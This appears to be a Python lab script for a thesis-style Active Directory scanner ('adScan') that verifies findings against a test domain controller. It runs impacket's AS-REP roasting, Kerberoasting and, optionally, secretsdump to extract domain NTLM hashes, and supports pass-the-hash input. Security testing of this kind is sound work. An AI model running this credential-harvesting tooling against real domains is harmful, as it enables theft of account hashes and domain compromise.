#!/usr/bin/env python3
"""Локальный верификатор находок для стенда diplom.local (запускается вручную)."""

import argparse
import json
import shutil
import subprocess
from datetime import datetime, timezone
from pathlib import Path


def run_cmd(cmd: list[str], out_file: Path) -> dict:
    if not shutil.which(cmd[0]):
        return {"tool": cmd[0], "status": "missing", "output_file": None}
    proc = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
    out_file.write_text(proc.stdout + ("\nSTDERR:\n" + proc.stderr if proc.stderr else ""), encoding="utf-8")
    return {
        "tool": cmd[0],
        "returncode": proc.returncode,
        "status": "ok" if proc.returncode == 0 else "error",
        "output_file": str(out_file),
    }


def main() -> None:
    parser = argparse.ArgumentParser(description="Lab proof runner for adScan")
    parser.add_argument("--dc-ip", default="192.168.10.10")
    parser.add_argument("--domain", default="diplom.local")
    parser.add_argument("--user", required=True)
    parser.add_argument("--password", default="")
    parser.add_argument("--hashes", default="", help="LM:NT for lab secretsdump")
    parser.add_argument("--include-secretsdump", action="store_true")
    parser.add_argument("--out-dir", default="artifacts/lab_proof")
    args = parser.parse_args()

    out_dir = Path(args.out_dir)
    out_dir.mkdir(parents=True, exist_ok=True)
    ts = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")

    target = f"{args.domain}/{args.user}"
    auth_tail = ["-hashes", args.hashes] if args.hashes else ([f":{args.password}"] if args.password else ["-no-pass"])

    checks = []
    np_cmd = ["impacket-GetNPUsers", "-dc-ip", args.dc_ip, "-request", f"{target}{auth_tail[0] if auth_tail[0].startswith(':') else ''}"]
    if args.hashes:
        np_cmd = ["impacket-GetNPUsers", "-dc-ip", args.dc_ip, "-hashes", args.hashes, "-request", target]
    checks.append(run_cmd(np_cmd, out_dir / f"getnpusers_{ts}.txt"))

    spn_cmd = ["impacket-GetUserSPNs", "-dc-ip", args.dc_ip, "-request"]
    if args.hashes:
        spn_cmd += ["-hashes", args.hashes, target]
    else:
        spn_cmd += [f"{target}:{args.password}", target]
    checks.append(run_cmd(spn_cmd, out_dir / f"getuserspns_{ts}.txt"))

    if args.include_secretsdump:
        sd_target = f"{target}@{args.dc_ip}"
        sd_cmd = ["impacket-secretsdump", "-just-dc-ntlm"]
        if args.hashes:
            sd_cmd += ["-hashes", args.hashes, sd_target]
        else:
            sd_cmd += [f"{target}:{args.password}@{args.dc_ip}"]
        checks.append(run_cmd(sd_cmd, out_dir / f"secretsdump_{ts}.txt"))

    summary = {
        "generated_at": datetime.now(timezone.utc).isoformat(),
        "domain": args.domain,
        "dc_ip": args.dc_ip,
        "checks": checks,
    }
    summary_path = out_dir / "proof_summary.json"
    summary_path.write_text(json.dumps(summary, ensure_ascii=False, indent=2), encoding="utf-8")
    print(f"Saved summary: {summary_path}")


if __name__ == "__main__":
    main()
